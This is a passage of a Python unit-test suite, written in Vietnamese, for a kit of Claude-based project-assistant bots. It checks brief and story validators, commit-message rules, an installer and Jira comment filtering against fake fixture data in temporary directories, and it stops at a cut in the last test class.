"""Test bộ kit trên dữ liệu giả. Chạy: python -m unittest discover -s tests -v

Không cần mạng, không cần PRISM thật. Repo PRISM giả được dựng tạm từ tests/du-lieu-gia/repo-prism.
"""

from __future__ import annotations

import importlib.util
import io
import json
import os
import re
import shutil
import sqlite3
import subprocess
import sys
import tempfile
import time
import unittest
from contextlib import redirect_stdout
from datetime import date, datetime, timedelta
from pathlib import Path

GOC = Path(__file__).resolve().parent.parent
DL = GOC / "tests" / "du-lieu-gia"


def nap(ten: str, duong_dan: Path):
    spec = importlib.util.spec_from_file_location(ten, duong_dan)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[ten] = mod
    spec.loader.exec_module(mod)
    return mod


kiem_brief = nap("kiem_brief", GOC / "bots/vision/skills/vision-kiem-brief/scripts/kiem_brief.py")
kiem_git_status = nap("kiem_git_status", GOC / "bots/bot-prism/skills/bot-prism-van-hanh/scripts/kiem_git_status.py")
so_blocker = nap("so_blocker", GOC / "bots/bot-prism/skills/bot-prism-van-hanh/scripts/so_blocker.py")
kiem_commit = nap("kiem_commit", GOC / "bots/bot-prism/skills/bot-prism-commit-cuc-bo/scripts/kiem_commit.py")
cai_dat = nap("cai_dat", GOC / "kit/cai_dat.py")
loc_comment = nap("loc_comment", GOC / "bots/foreign-minister/skills/fm-gom-cau-hoi/scripts/loc_comment.py")
kiem_story = nap("kiem_story", GOC / "bots/foreign-minister/skills/fm-soat-dor/scripts/kiem_story.py")
kiem_lo_ghi = nap("kiem_lo_ghi", GOC / "bots/karen-giu-so/skills/karen-ghi-so/scripts/kiem_lo_ghi.py")
tinh_diem = nap("tinh_diem", GOC / "bots/happy-hogan-giam-khao/skills/hh-tinh-diem/scripts/tinh_diem.py")
loi_lap = nap("loi_lap", GOC / "bots/happy-hogan-giam-khao/skills/hh-tinh-diem/scripts/loi_lap.py")
sinh_tc = nap("sinh_tc", GOC / "bots/foreign-minister/skills/fm-goi-ban-giao/scripts/sinh_tc.py")
kiem_bao_cao = nap("kiem_bao_cao", GOC / "bots/karen-giu-so/skills/karen-bao-cao-tuan/scripts/kiem_bao_cao.py")
kiem_hop_dong = nap("kiem_hop_dong", GOC / "bots/dum-e-prototype-builder/skills/dume-hop-dong-dung/scripts/kiem_hop_dong.py")
kiem_html = nap("kiem_html", GOC / "bots/dum-e-prototype-builder/skills/dume-dung-prototype/scripts/kiem_html.py")
kiem_ban_tin = nap("kiem_ban_tin", GOC / "bots/friday/skills/friday-ban-tin-tuan/scripts/kiem_ban_tin.py")
chong_trung = nap("chong_trung", GOC / "bots/friday/skills/friday-quet-tin/scripts/chong_trung.py")
kiem_tong_hop = nap("kiem_tong_hop", GOC / "bots/pepper-potts/skills/pepper-tong-hop-yeu-cau/scripts/kiem_tong_hop.py")
dinh_tuyen = nap("dinh_tuyen", GOC / "bots/jarvis/skills/jarvis-nhan-viec/scripts/dinh_tuyen.py")
gom_bai_hoc = nap("gom_bai_hoc", GOC / "bots/tony/skills/tony-ra-bai-hoc/scripts/gom_bai_hoc.py")
ghi_su_kien = nap("ghi_su_kien", GOC / "skills/ban-giao-bot/scripts/ghi_su_kien.py")
so_tuan = nap("so_tuan", GOC / "bots/karen-giu-so/skills/karen-so-tuan/scripts/so_tuan.py")
soat_kit = nap("soat_kit", GOC / "bots/tony/skills/tony-soat-doi/scripts/soat_kit.py")
phien_ban = nap("phien_ban", GOC / "kit/phien_ban.py")
migrate_ho_so = nap("migrate_ho_so", GOC / "kit/migrate_ho_so.py")
kiem_goi = nap("kiem_goi", GOC / "bots/vision/skills/vision-kiem-brief/scripts/kiem_goi.py")
mo_phien = nap("mo_phien", GOC / "kit/mo_phien.py")
the_diem = nap("the_diem", GOC / "bots/tony/skills/tony-ra-bai-hoc/scripts/the_diem.py")
so_jira = nap("so_jira", GOC / "bots/foreign-minister/skills/fm-dang-jira/scripts/so_jira.py")
DL_RETRO = DL / "retro"
DL_FM = DL / "foreign-minister"
DL_KAREN = DL / "karen"
DL_HH = DL / "happy-hogan"


def git(repo: Path, *ts: str) -> str:
    return subprocess.run(["git", "-C", str(repo), *ts], check=True, capture_output=True, text=True).stdout.strip()


def im_lang(ham, *ts, **kw):
    with redirect_stdout(io.StringIO()) as buf:
        kq = ham(*ts, **kw)
    return kq, buf.getvalue()


class CoRepoGia(unittest.TestCase):
    def setUp(self):
        self.tam = Path(tempfile.mkdtemp())
        self.repo = self.tam / "repo-prism"
        shutil.copytree(DL / "repo-prism", self.repo)
        git(self.repo, "init", "-q")
        git(self.repo, "add", "-A")
        git(self.repo, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "gia")
        self.commit = git(self.repo, "rev-parse", "HEAD")

    def tearDown(self):
        shutil.rmtree(self.tam, ignore_errors=True)


class TestKiemBrief(CoRepoGia):
    def chay(self, ten_brief: str, giai_doan="ban-giao", commit=True):
        brief = self.tam / ten_brief
        brief.write_text((DL / ten_brief).read_text(encoding="utf-8").replace("COMMIT", self.commit),
                         encoding="utf-8")
        b = kiem_brief.doc_brief(brief)
        repo = kiem_brief.Repo(self.repo, self.commit if commit else None)
        return {k.ma: k for k in kiem_brief.chay(b, repo, giai_doan)}

    def test_brief_dat_khong_co_loi(self):
        kq = self.chay("brief-dat.md")
        self.assertEqual([m for m, k in kq.items() if k.trang_thai == kiem_brief.LOI], [])

    def test_brief_dat_van_bao_ma_sot_va_pack_draft(self):
        k10 = self.chay("brief-dat.md")["K10"]
        self.assertEqual(k10.trang_thai, kiem_brief.CAN_XET)
        noi = " ".join(k10.chi_tiet)
        self.assertIn("AC-102", noi)   # AC khác đang dẫn tới BR-002 mà §16 chưa có
        self.assertIn("pack-a", noi)   # pack DRAFT của người khác cùng sửa BR-002

    def test_brief_loi_bat_du_loi(self):
        kq = self.chay("brief-loi.md", commit=False)
        loi = {m for m, k in kq.items() if k.trang_thai == kiem_brief.LOI}
        self.assertEqual(loi, {"K01", "K03", "K04", "K05", "K06", "K07"})
        self.assertIn("PERSONA-009", " ".join(kq["K04"].chi_tiet))
        self.assertNotIn("BR-005", " ".join(kq["K04"].chi_tiet))  # BRD-BR-005 chỉ báo ở K03
        self.assertEqual(kq["K09"].trang_thai, kiem_brief.CAN_XET)

    def test_khong_repo_thi_khong_kiem_duoc(self):
        b = kiem_brief.doc_brief(DL / "brief-dat.md")
        kq = {k.ma: k for k in kiem_brief.chay(b, None, "nhap")}
        self.assertEqual(kq["K04"].trang_thai, kiem_brief.KHONG_KIEM)
        self.assertEqual(kq["K10"].trang_thai, kiem_brief.KHONG_KIEM)

    def test_ma_thoat(self):
        rc, _ = im_lang(kiem_brief.main, [str(DL / "brief-loi.md")])
        self.assertEqual(rc, 1)


class TestGitStatus(CoRepoGia):
    def test_chi_file_cho_phep(self):
        moi = self.repo / "docs/sprint-v2/product/proposals/prd-v2.md"
        moi.parent.mkdir(parents=True, exist_ok=True)
        moi.write_text("x", encoding="utf-8")
        rc, _ = im_lang(kiem_git_status.main, ["--repo", str(self.repo), "--cho-phep", "docs/sprint-v*/product/"])
        self.assertEqual(rc, 0)

    def test_file_la_thi_dung(self):
        (self.repo / "docs/product/prd.md").write_text("sửa tay", encoding="utf-8")
        rc, ra = im_lang(kiem_git_status.main, ["--repo", str(self.repo), "--cho-phep", "docs/sprint-v*/product/"])
        self.assertEqual(rc, 1)
        self.assertIn("docs/product/prd.md", ra)


class TestSoBlocker(unittest.TestCase):
    def test_tach_moi_va_cu(self):
        with tempfile.TemporaryDirectory() as t:
            a, b = Path(t) / "a.txt", Path(t) / "b.txt"
            a.write_text("blocker [XS-1]: R1-07 pack-a sửa BR-002\nok\n", encoding="utf-8")
            b.write_text("blocker [XS-1]: R2-07 pack-a sửa BR-002\nblocker [PROD-1]: US-010 thiếu persona\n",
                         encoding="utf-8")
            _, ra = im_lang(so_blocker.main, [str(a), str(b)])
            self.assertIn("Mới: 1 · Đã hết: 0 · Còn nguyên: 1", ra)


class TestKiemCommit(unittest.TestCase):
    REGEX = r"^[A-Z][A-Z0-9]+-\d+ (docs|chore)\([A-Za-z0-9-]+\): .+"

    def chay(self, message: str) -> int:
        with tempfile.TemporaryDirectory() as t:
            f = Path(t) / "msg.txt"
            f.write_text(message, encoding="utf-8")
            rc, _ = im_lang(kiem_commit.main, [str(f), "--toi-da", "100", "--regex", self.REGEX,
                                               "--cam", "Co-Authored-By"])
            return rc

    def test_dat(self):
        self.assertEqual(self.chay("JIRA-01 docs(product): import gợi ý hồ sơ\n\nMã mới: BR-003\nKiểm: 4/4 chạy"), 0)

    def test_qua_dai_thieu_body_co_dong_cam(self):
        self.assertEqual(self.chay("JIRA-01 docs(product): " + "x" * 90), 1)
        self.assertEqual(self.chay("JIRA-01 docs(product): a\n\nbody\nCo-Authored-By: bot"), 1)
        self.assertEqual(self.chay("Merge branch 'sprint/2'\n\nbody"), 1)


class TestCaiDat(CoRepoGia):
    def ho_so(self) -> Path:
        p0 = self.tam / "phase0"
        p0.mkdir()
        hs = self.tam / "ho-so" / "du-an-gia.yaml"
        hs.parent.mkdir()
        hs.write_text(
            "du_an: du-an-gia\nten_hien_thi: Dự án giả\nco_prism: true\n"
            f"thu_muc:\n  phase0: '{p0.as_posix()}'\n  repo_prism: '{self.repo.as_posix()}'\n"
            "prism:\n  nhanh_sprint: sprint/2\n  lenh_import: 'import product'\n"
            "commit:\n  mau_subject: '<JIRA-KEY> <type>(<scope>): <tóm tắt>'\n",
            encoding="utf-8")
        return hs

    def test_ke_hoach_khong_ghi(self):
        hs, home = self.ho_so(), self.tam / "home"
        rc, ra = im_lang(cai_dat.main, ["cai", "--ho-so", str(hs), "--home", str(home)])
        self.assertEqual(rc, 0)
        self.assertIn("KẾ HOẠCH", ra)
        self.assertFalse(home.exists())
        self.assertFalse((self.tam / "phase0" / "CLAUDE.md").exists())

    def test_cai_that_va_chay_lai(self):
        hs, home = self.ho_so(), self.tam / "home"
        rc, _ = im_lang(cai_dat.main, ["cai", "--ho-so", str(hs), "--home", str(home), "--that"])
        self.assertEqual(rc, 0)
        vision = (self.tam / "phase0" / "CLAUDE.md").read_text(encoding="utf-8")
        self.assertIn("Dự án giả", vision)
        self.assertNotIn("{{", vision)
        self.assertTrue((home / ".claude/tony-agents/du-an-gia/bot-prism.md").is_file())
        self.assertIn("@~/.claude/tony-agents/du-an-gia/bot-prism.md",
                      (self.repo / "CLAUDE.local.md").read_text(encoding="utf-8"))
        self.assertEqual(git(self.repo, "status", "--porcelain"), "")  # CLAUDE.local.md bị exclude
        for ten in ("ban-giao-bot", "bot-prism-van-hanh", "bot-prism-commit-cuc-bo"):   # skill toàn máy
            self.assertTrue((home / ".claude/skills" / ten / "SKILL.md").is_file(), ten)
        for ten in ("vision-kiem-brief", "vision-chay-vong", "dume-hop-dong-dung"):        # kit 1.4: theo thư mục bot
            self.assertTrue((self.tam / "phase0/.claude/skills" / ten / "SKILL.md").is_file(), ten)
            self.assertFalse((home / ".claude/skills" / ten).exists(), ten)
        ban_cat = home / ".claude/tony-agents/du-an-gia/ho-so/vision.yaml"
        self.assertIn(ban_cat.as_posix(), vision)
        self.assertIn("nhanh_sprint", ban_cat.read_text(encoding="utf-8"))
        self.assertTrue((self.tam / "phase0" / "_ban-giao").is_dir())
        # chạy lại không nhân đôi dòng exclude
        im_lang(cai_dat.main, ["cai", "--ho-so", str(hs), "--home", str(home), "--that"])
        exclude = (self.repo / ".git/info/exclude").read_text(encoding="utf-8")
        self.assertEqual(exclude.count("CLAUDE.local.md"), 1)

    def test_khong_ghi_de_file_cua_anh(self):
        hs, home = self.ho_so(), self.tam / "home"
        (self.tam / "phase0" / "CLAUDE.md").write_text("file anh tự viết", encoding="utf-8")
        im_lang(cai_dat.main, ["cai", "--ho-so", str(hs), "--home", str(home), "--that"])
        self.assertEqual((self.tam / "phase0" / "CLAUDE.md").read_text(encoding="utf-8"), "file anh tự viết")
        self.assertTrue((self.tam / "phase0" / "CLAUDE.tony-agents-moi.md").is_file())

    def test_ho_so_cat_ghi_de_khi_ho_so_goc_doi(self):
        """BH: hồ sơ gốc đổi thì bản cắt theo bot phải được ghi đè, không ghi sang .tony-agents-moi.yaml."""
        hs, home = self.ho_so(), self.tam / "home"
        im_lang(cai_dat.main, ["cai", "--ho-so", str(hs), "--home", str(home), "--that"])
        thu_muc = home / ".claude/tony-agents/du-an-gia/ho-so"
        ban_cat = thu_muc / "vision.yaml"
        self.assertTrue(ban_cat.read_text(encoding="utf-8").startswith(cai_dat.DAU_SINH_HO_SO))
        hs.write_text(hs.read_text(encoding="utf-8").replace("sprint/2", "sprint/12345"), encoding="utf-8")
        rc, ra = im_lang(cai_dat.main, ["cai", "--ho-so", str(hs), "--home", str(home), "--that"])
        self.assertIn("12345", ban_cat.read_text(encoding="utf-8"))
        self.assertFalse(list(thu_muc.glob("*.tony-agents-moi*")), ra)
        self.assertNotIn("ho-so/vision.yaml đã có và không do kit sinh ra", ra)
        # file anh tự viết ở đúng chỗ đó thì vẫn không bị ghi đè
        ban_cat.write_text("du_an: anh-tu-viet\n", encoding="utf-8")
        im_lang(cai_dat.main, ["cai", "--ho-so", str(hs), "--home", str(home), "--that"])
        self.assertEqual(ban_cat.read_text(encoding="utf-8"), "du_an: anh-tu-viet\n")
        self.assertTrue((thu_muc / "vision.tony-agents-moi.yaml").is_file())

    def test_kiem_ho_so(self):
        rc, ra = im_lang(cai_dat.main, ["kiem", "--ho-so", str(self.ho_so())])
        self.assertEqual(rc, 0, ra)


class TestLocComment(unittest.TestCase):
    def setUp(self):
        self.ds = json.loads((DL_FM / "comment.json").read_text(encoding="utf-8"))

    def test_loc_va_goi_y(self):
        kq = {x["id"]: x for x in loc_comment.loc(self.ds, ["<PO>"], {"qc": ["<QC-1>"]}, loc_comment.DAU_BOT_DOR, set())}
        self.assertNotIn("1005", kq)                                  # comment của anh bị bỏ
        self.assertEqual(kq["1002"]["vai"], "bot-dor")
        self.assertEqual(kq["1002"]["uu_tien"], "cao")                # Chưa Ready
        self.assertEqual(kq["1001"]["vai"], "qc")
        self.assertEqual(kq["1001"]["ma"], ["AC-101", "US-010"])
        self.assertEqual(kq["1003"]["loai"], "e")                     # Retest ĐẠT chỉ báo tin
        self.assertEqual(kq["1004"]["loai"], "d")
        self.assertTrue(any("yêu cầu ghi" in g for g in kq["1004"]["ghi_chu"]))
        self.assertTrue(any("anh đã comment sau" in g for g in kq["1003"]["ghi_chu"]))
        self.assertEqual(kq["chat-2026-12-05-1"]["uu_tien"], "cao")   # có @mention anh
        self.assertEqual(list(kq)[0], "1002")                         # câu chặn sprint lên đầu

    def test_bo_comment_da_co_the(self):
        with tempfile.TemporaryDirectory() as t:
            tt = Path(t) / "TRANG-THAI.md"
            tt.write_text("| `1001` | JIRA-01 | b | cho-anh |\n", encoding="utf-8")
            kq = loc_comment.loc(self.ds, ["<PO>"], {}, loc_comment.DAU_BOT_DOR, loc_comment.da_xu_ly(tt))
            self.assertNotIn("1001", [x["id"] for x in kq])

    def test_nhan_goi_y(self):
        kq = {x["id"]: x for x in loc_comment.loc(self.ds, ["<PO>"], {}, loc_comment.DAU_BOT_DOR, set())}
        self.assertEqual(kq["1002"]["nhan"], loc_comment.NHAN_CAN_CHOT)          # dor
        self.assertEqual(kq["1004"]["nhan"], loc_comment.NHAN_CAN_CHOT)          # d
        self.assertEqual(kq["1003"]["nhan"], loc_comment.NHAN_BAO_TIN)           # e
        self.assertTrue(kq["1001"]["nhan"].startswith(loc_comment.NHAN_TRA_LOI))  # a/b: còn phải tra nguồn
        self.assertIn("Nhãn (gợi ý)", loc_comment.bang(list(kq.values())))

    def test_mac_dinh_khong_loc_theo_tag(self):
        kq = loc_comment.loc(self.ds, ["<PO>"], {}, loc_comment.DAU_BOT_DOR, set())
        self.assertEqual(len(kq), 5)


class TestLocCommentTheoTag(unittest.TestCase):
    """jira.chi_doc_khi_tag (kit 1.2)."""

    def setUp(self):
        self.ds = json.loads((DL_FM / "comment-tag.json").read_text(encoding="utf-8"))

    def ids(self, **kw):
        kw.setdefault("chi_khi_tag", True)
        return [x["id"] for x in loc_comment.loc(self.ds, ["<PO>"], {"qc": ["<QC-1>"]},
                                                 loc_comment.DAU_BOT_DOR, set(), **kw)]

    def test_chi_giu_comment_tag_anh_va_reply(self):
        ids = self.ids()
        self.assertIn("2001", ids)        # @<PO> trong nội dung
        self.assertIn("2002", ids)        # reply comment tag anh
        self.assertIn("2003", ids)        # reply của reply
        self.assertIn("2005", ids)        # trường mention (Jira trả dạng cấu trúc)
        self.assertIn("2007", ids)        # reply comment của chính anh
        self.assertNotIn("2004", ids)     # không tag anh
        self.assertNotIn("2006", ids)     # comment của anh vẫn bị bỏ
        self.assertNotIn("2008", ids)     # @<PO>x không phải tag anh
        self.assertNotIn("2010", ids)     # tag người khác

    def test_bot_dor_van_gom_theo_mac_dinh(self):
        self.assertIn("2009", self.ids())
        self.assertNotIn("2009", self.ids(gom_dor_khi_tag=False))

    def test_ten_tag_rieng(self):
        ids = self.ids(ten_tag=["<PO-tat>"])
        self.assertIn("2010", ids)        # tag tên tắt
        self.assertNotIn("2001", ids)     # ten_tag thay cho ten_po khi khai báo
        self.assertNotIn("2006", ids)     # vẫn bỏ comment của anh theo ten_po
        self.assertIn("2007", ids)        # reply comment của anh vẫn giữ

    def test_tat_thi_giu_het(self):
        self.assertEqual(len(self.ids(chi_khi_tag=False)), 9)   # 10 comment, bỏ 1 của anh

    def test_vong_tra_loi_khong_treo(self):
        ds = [{"id": "a", "tra_loi_cho": "b", "tac_gia": "x", "noi_dung": "?"},
              {"id": "b", "tra_loi_cho": "a", "tac_gia": "y", "noi_dung": "?"}]
        self.assertEqual(loc_comment.loc(ds, ["<PO>"], {}, "", set(), chi_khi_tag=True), [])

    def test_doc_ho_so_va_cli(self):
        with tempfile.TemporaryDirectory() as t:
            hs = Path(t) / "ho-so.yaml"
            hs.write_text('jira:\n  ten_po: ["<PO>"]\n  chi_doc_khi_tag: true\n', encoding="utf-8")
            ra = Path(t) / "hang-doi.json"
            im_lang(loc_comment.main, [str(DL_FM / "comment-tag.json"), "--ho-so", str(hs), "--ra", str(ra), "--json"])
            ids = [x["id"] for x in json.loads(ra.read_text(encoding="utf-8"))]
            self.assertIn("2009", ids)
            self.assertNotIn("2004", ids)
            hs.write_text('jira:\n  ten_po: ["<PO>"]\n', encoding="utf-8")
            _, out = im_lang(loc_comment.main, [str(DL_FM / "comment-tag.json"), "--ho-so", str(hs), "--chi-khi-tag"])
            self.assertIn("chỉ comment tag anh + bot DoR", out)
            self.assertNotIn("`2004`", out)

    def test_mau_ho_so_co_truong_moi(self):
        jira = loc_comment.doc_yaml(GOC / "profiles/_mau/ho-so-du-an.yaml")["jira"]
        self.assertIs(jira["chi_doc_khi_tag"], False)
        self.assertEqual(jira["ten_tag"], [])
        self.assertIs(jira["gom_bot_dor_khi_tag"], True)


class TestKiemStory(unittest.TestCase):
    def chay(self, ten: str) -> dict:
        st = kiem_story.doc_story(DL_FM / ten)
        ma = kiem_story.doc_ma(DL_FM / "ma-hop-le.txt")
        return {k.ma: k for k in kiem_story.kiem(st, ma, kiem_story.MAU_TITLE)}

    def test_story_dat(self):
        kq = self.chay("story-dat.md")
        self.assertEqual([m for m, k in kq.items() if k.trang_thai == kiem_story.LOI], [])
        self.assertEqual(kq["D2"].trang_thai, kiem_story.BOT_XET)

    def test_story_loi(self):
        kq = self.chay("story-loi.md")
        loi = {m for m, k in kq.items() if k.trang_thai == kiem_story.LOI}
        self.assertEqual(loi, {"D1", "D4", "D6", "S1", "S2", "S4", "S5"})
        self.assertIn("AC-999", " ".join(kq["S4"].chi_tiet))
        rc, _ = im_lang(kiem_story.main, [str(DL_FM / "story-loi.md")])
        self.assertEqual(rc, 1)


class TestKiemLoGhi(unittest.TestCase):
    def setUp(self):
        self.cau_truc = kiem_lo_ghi.doc_yaml(kiem_lo_ghi.CAU_TRUC_MAC_DINH)

    def test_lo_dat(self):
        loi, canh_bao = kiem_lo_ghi.kiem(kiem_lo_ghi.doc_yaml(DL_KAREN / "lo-dat.yaml"), self.cau_truc, [])
        self.assertEqual(loi, [])
        self.assertEqual(canh_bao, [])

    def test_lo_loi(self):
        loi, _ = kiem_lo_ghi.kiem(kiem_lo_ghi.doc_yaml(DL_KAREN / "lo-loi.yaml"), self.cau_truc, [])
        noi = "\n".join(loi)
        for y in ("không tự thêm cột", "thiếu Nguồn", "YYYY-MM-DD", "không hợp lệ", "Đã thay thế",
                  "email", "phải có 'khoa'", "cột Trả lời trống", "so_la"):
            self.assertIn(y, noi)

    def test_chu_de_moi_canh_bao(self):
        _, canh_bao = kiem_lo_ghi.kiem(kiem_lo_ghi.doc_yaml(DL_KAREN / "lo-dat.yaml"), self.cau_truc, ["consent"])
        self.assertTrue(any("liên kết" in c for c in canh_bao))

    def test_ghi_cuc_bo_can_duyet_va_sua_dong(self):
        with tempfile.TemporaryDirectory() as t:
            so = Path(t) / "so"
            lo = str(DL_KAREN / "lo-dat.yaml")
            rc, _ = im_lang(kiem_lo_ghi.main, [lo, "--ghi-cuc-bo", str(so)])
            self.assertEqual(rc, 1)                                   # chưa có --anh-da-duyet
            self.assertFalse(so.exists())
            # dòng cũ phải có sẵn thì mới sửa được
            so.mkdir()
            (so / "quyet-dinh.md").write_text(
                "# Quyết định\n\n| Quyết định | Chủ đề | Ngày | Người chốt | Lý do | Phương án bị loại | Nguồn | Trạng thái |\n"
                "|---|---|---|---|---|---|---|---|\n"
                "| Epic-A: cài lại app là thiết bị mới | liên kết | 2026-11-20 | PO | x |  | y | Đã chốt |\n",
                encoding="utf-8")
            rc, _ = im_lang(kiem_lo_ghi.main, [lo, "--ghi-cuc-bo", str(so), "--anh-da-duyet"])
            self.assertEqual(rc, 0)
            qd = (so / "quyet-dinh.md").read_text(encoding="utf-8")
            self.assertIn("| Epic-A: cài lại app là thiết bị mới | liên kết | 2026-11-20 | PO | x |  | y | Đã thay thế |", qd)
            self.assertIn("Epic-A: cài lại app trên cùng máy là thiết bị cũ", qd)
            self.assertTrue((so / "cau-hoi-mo.md").is_file())


class TestCaiDatDot2(CoRepoGia):
    def ho_so(self, them: str = "") -> Path:
        p0 = self.tam / "phase0"
        p0.mkdir(exist_ok=True)
        hs = self.tam / "ho-so" / "du-an-gia.yaml"
        hs.parent.mkdir(exist_ok=True)
        hs.write_text(
            "du_an: du-an-gia\nten_hien_thi: Dự án giả\nco_prism: true\n"
            f"thu_muc:\n  phase0: '{p0.as_posix()}'\n  repo_prism: '{self.repo.as_posix()}'\n{them}"
            "prism:\n  nhanh_sprint: sprint/2\n  lenh_import: 'import product'\n"
            "commit:\n  mau_subject: '<JIRA-KEY> <type>(<scope>): <tóm tắt>'\n"
            "jira:\n  cach_noi: orca\n  jql_quet: 'project = KEY'\n  ten_po: ['<PO>']\n"
            "bot_bat:\n  vision: true\n  bot_prism: true\n  foreign_minister: true\n  karen: true\n",
            encoding="utf-8")
        return hs

    def test_cai_dot_2(self):
        hs, home = self.ho_so(), self.tam / "home"
        rc, ra = im_lang(cai_dat.main, ["cai", "--ho-so", str(hs), "--home", str(home), "--that"])
        self.assertEqual(rc, 0, ra)
        fm, karen = self.tam / "du-an-gia-foreign-minister", self.tam / "du-an-gia-karen-giu-so"
        noi = (fm / "CLAUDE.md").read_text(encoding="utf-8")
        self.assertIn("Foreign Minister", noi)
        self.assertNotIn("{{", noi)
        self.assertNotIn("{{", (karen / "CLAUDE.md").read_text(encoding="utf-8"))
        for d in ("hang-doi", "the", "soat-dor"):
            self.assertTrue((fm / d).is_dir(), d)
        for d in ("lo-ghi", "doi-chieu", "trang", "so"):
            self.assertTrue((karen / d).is_dir(), d)
        for tm, ten in ((fm, "fm-gom-cau-hoi"), (fm, "fm-soan-tra-loi"), (fm, "fm-soat-dor"), (fm, "fm-dang-jira"),
                        (karen, "karen-ghi-so"), (karen, "karen-doi-chieu"), (karen, "karen-trang-tong-hop"),
                        (self.tam / "phase0", "vision-chay-vong")):
            self.assertTrue((tm / ".claude/skills" / ten / "SKILL.md").is_file(), ten)
        self.assertTrue((fm / ".claude/skills/fm-soat-dor/checklist-dor-ban-0.md").is_file())
        self.assertFalse((karen / ".claude/skills/fm-gom-cau-hoi").exists())            # bot chỉ thấy skill của mình
        # hồ sơ cắt: Karen không thấy khối jira, Foreign Minister có
        hs_karen = (home / ".claude/tony-agents/du-an-gia/ho-so/karen-giu-so.yaml").read_text(encoding="utf-8")
        hs_fm = (home / ".claude/tony-agents/du-an-gia/ho-so/foreign-minister.yaml").read_text(encoding="utf-8")
        self.assertNotIn("jql_quet", hs_karen)
        self.assertIn("jql_quet", hs_fm)
        self.assertIn("ho-so/foreign-minister.yaml", noi)
        # TRANG-THAI.md bot đã sửa thì chạy lại không ghi đè
        (fm / "TRANG-THAI.md").write_text("bot đã ghi", encoding="utf-8")
        im_lang(cai_dat.main, ["cai", "--ho-so", str(hs), "--home", str(home), "--that"])
        self.assertEqual((fm / "TRANG-THAI.md").read_text(encoding="utf-8"), "bot đã ghi")
        self.assertFalse(list(fm.glob("*.tony-agents-moi*")))
        rc, ra = im_lang(cai_dat.main, ["kiem", "--ho-so", str(hs)])
        self.assertEqual(rc, 0, ra)

    def test_khong_bat_thi_khong_cai(self):
        hs, home = self.ho_so(), self.tam / "home"
        hs.write_text(hs.read_text(encoding="utf-8").replace("foreign_minister: true", "foreign_minister: false"),
                      encoding="utf-8")
        im_lang(cai_dat.main, ["cai", "--ho-so", str(hs), "--home", str(home), "--that"])
        self.assertFalse((self.tam / "du-an-gia-foreign-minister").exists())
        self.assertFalse((home / ".claude/skills/fm-gom-cau-hoi").exists())
        self.assertTrue((self.tam / "du-an-gia-karen-giu-so/.claude/skills/karen-ghi-so").is_dir())

    def test_thu_muc_bot_trong_phase0_la_loi(self):
        hs = self.ho_so(f"  karen: '{(self.tam / 'phase0' / 'karen').as_posix()}'\n")
        rc, ra = im_lang(cai_dat.main, ["kiem", "--ho-so", str(hs)])
        self.assertEqual(rc, 1)
        self.assertIn("thu_muc.phase0", ra)


class TestTinhDiem(unittest.TestCase):
    def bang(self, ten: str) -> dict:
        return tinh_diem.doc_yaml(DL_HH / ten)

    def test_tc4_bang_0_la_tra_lai(self):
        kq = tinh_diem.tinh(self.bang("cham/2026-12-05-viec-a/vong-1.yaml"))
        self.assertTrue(kq.hop_le, kq.loi_bang)
        self.assertEqual(kq.tong, 70.0)                               # 20 + 10 + 25 + 0 + 15
        self.assertEqual(kq.ket_luan, tinh_diem.TRA_LAI)
        self.assertTrue(any("TC4" in l for l in kq.ly_do))

    def test_dat_khi_du_nguong(self):
        kq = tinh_diem.tinh(self.bang("cham/2026-12-05-viec-a/vong-2.yaml"))
        self.assertEqual((kq.tong, kq.ket_luan), (90.0, tinh_diem.DAT))
        self.assertEqual(tinh_diem.tinh(self.bang("cham/2026-12-05-viec-a/vong-2.yaml"), 95).ket_luan,
                         tinh_diem.TRA_LAI)

    def test_loi_nghiem_trong_chan_du_diem_cao(self):
        kq = tinh_diem.tinh(self.bang("cham/2026-12-06-viec-b/vong-1.yaml"))
        self.assertEqual(kq.tong, 90.0)                               # rubric bàn giao
        self.assertEqual(kq.ket_luan, tinh_diem.TRA_LAI)
        self.assertEqual(len(kq.loi_nghiem_trong), 1)

    def test_bang_chua_hop_le(self):
        kq = tinh_diem.tinh(self.bang("bang-loi.yaml"))
        self.assertFalse(kq.hop_le)
        noi = "\n".join(kq.loi_bang)
        for y in ("không thuộc rubric", "thiếu file_duoc_cham", "nguon_doi_chieu", "TC1: mức phải là",
                  "TC2: mức 5 mà không có lỗi", "loai_loi viết chữ thường", "mức 10", "TC5: thiếu"):
            self.assertIn(y, noi)
        rc, _ = im_lang(tinh_diem.main, [str(DL_HH / "bang-loi.yaml")])
        self.assertEqual(rc, 2)

    def test_ma_thoat(self):
        self.assertEqual(im_lang(tinh_diem.main, [str(DL_HH / "cham/2026-12-05-viec-a/vong-2.yaml")])[0], 0)
        self.assertEqual(im_lang(tinh_diem.main, [str(DL_HH / "cham/2026-12-05-viec-a/vong-1.yaml")])[0], 1)


class TestLoiLap(unittest.TestCase):
    def test_lap_qua_viec_va_sua_chua_an(self):
        kq = loi_lap.phan_tich(loi_lap.quet(DL_HH / "cham"), set())
        self.assertEqual([x["loai_loi"] for x in kq["lap_qua_viec"]], ["cau-chu-loi-thieu"])
        self.assertEqual(kq["lap_qua_viec"][0]["bot"], ["foreign-minister", "vision"])
        self.assertEqual(kq["sua_chua_an"],
                         [{"loai_loi": "vong-doi-thieu-trang-thai-loi", "viec": "2026-12-05-viec-a", "vong": [1, 2]}])

    def test_bo_qua_loai_da_de_xuat(self):
        with tempfile.TemporaryDirectory() as t:
            (Path(t) / "2026-12-07-cau-chu.md").write_text("loai_loi: `cau-chu-loi-thieu`\n", encoding="utf-8")
            kq = loi_lap.phan_tich(loi_lap.quet(DL_HH / "cham"), loi_lap.da_de_xuat(Path(t)))
            self.assertEqual(kq["lap_qua_viec"], [])


class TestSinhTc(unittest.TestCase):
    def test_moi_ac_mot_tc_va_cau_chu_chua_co_ac(self):
        st = sinh_tc.kiem_story.doc_story(DL_FM / "story-dat.md")
        tc, thieu = sinh_tc.sinh(st)
        self.assertEqual([x["ac"] for x in tc], ["AC-101", "AC-102"])
        self.assertEqual(tc[1]["ket_qua"], 'về màn đăng nhập, hiện "Phiên đăng nhập đã hết hạn"')
        self.assertIn("đối chiếu nguyên văn câu chữ", tc[1]["bang_chung"])
        self.assertEqual(thieu, ["Không có kết nối mạng"])
        md = sinh_tc.thanh_md(st, tc, thieu)
        self.assertIn("[CẦN QC XÉT]", md)
        self.assertNotIn("TC-", md)                                   # mã TC do QC đặt


class TestKiemBaoCao(unittest.TestCase):
